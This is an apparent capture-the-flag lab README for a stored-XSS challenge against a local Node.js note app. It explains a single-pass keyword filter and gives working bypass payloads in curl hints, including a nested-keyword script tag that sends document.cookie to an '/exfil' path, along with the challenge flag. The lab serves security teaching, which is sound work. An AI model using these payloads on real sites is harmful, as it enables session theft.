# Stored XSS — Hard

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Hard — keyword-stripping filter, single pass (not recursive)

## Real-World Context

This is a well-documented, real filter-evasion technique — see the OWASP
XSS Filter Evasion Cheat Sheet's "Malformed Tags" section, which gives
almost exactly this payload. Naive filters that strip a dangerous
keyword *once* rather than repeating the strip until no matches remain
are a recurring real-world bug, because the fix looks obviously correct
in a quick read of the code.

## Objective

NoteDrop's filter now strips the keywords `script`, `onload`, `onerror`,
and `onclick` (case-insensitive) from posted content — not just a whole
tag. Your medium-tier SVG payload is dead: `onload` itself gets ripped
out, leaving an inert, malformed attribute. Find the gap in how the
stripping actually works.

Flag: `FLAG{stored_xss_hard_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11103
```

Visit: `http://localhost:11103`

## Tools to Use

- **Burp Suite** (Repeater) — post candidate payloads and inspect
  exactly what survives in the stored HTML
- **curl** — to post the working payload and trigger/poll the review

## Hints

1. Confirm `<svg onload=...>` is dead now — check the stored HTML, not
   just whether it executes.
2. The filter does `input.replace(/script/gi, '')` (and similarly for
   the other three words) — once each, not in a loop until clean.
3. What happens if the keyword appears *inside itself* — i.e., you
   write a version of the word with extra copies of its own letters
   stuffed in the middle?
4. Specifically: if removing one match causes the text immediately
   before and after it to become adjacent, does *that* newly-joined
   text get checked again?

## Curl Hints

```bash
# Confirm the medium-tier bypass is dead:
curl -s -X POST http://localhost:11103/notes \
  --data-urlencode 'content=<svg onload=fetch(1)>'
curl -s http://localhost:11103/notes   # note: "onload" is gone, attribute is malformed

# The reconstruction bypass — stripping "script" out of "scrscriptipt"
# leaves "scr" + "ipt", which is "script" all over again:
curl -s -X POST http://localhost:11103/notes \
  --data-urlencode 'content=<scrscriptipt>fetch("/exfil?stolen="+document.cookie)</scrscriptipt>'

curl -s http://localhost:11103/flag-for-review
sleep 2
curl -s http://localhost:11103/check-solve
```

## What's Actually Happening (read after solving)

```js
function weakFilter(input) {
  let out = input;
  for (const word of ['script', 'onload', 'onerror', 'onclick']) {
    out = out.replace(new RegExp(word, 'gi'), '');   // 🚨 single pass, not recursive
  }
  return out;
}
```

`"scrscriptipt"` contains `"script"` starting at index 3. Removing it
leaves `"scr"` (indices 0–2) joined directly to `"ipt"` (indices 9–11) —
which spells `"script"` again, but the `.replace()` call has already
finished; it never looks at its own output a second time. The same
trick works on `onload`, `onerror`, and `onclick` too. The actual fix
isn't "loop the replace until stable" either (that has its own classic
failure modes with cleverly overlapping patterns) — it's to parse the
HTML properly (a real parser, not string matching) and work on the
resulting tree, or better, to HTML-encode user content on output and
not try to "clean" it as HTML at all unless rich text is a genuine
product requirement — in which case use an actively maintained
allowlist-based sanitizer library, never hand-rolled regex.
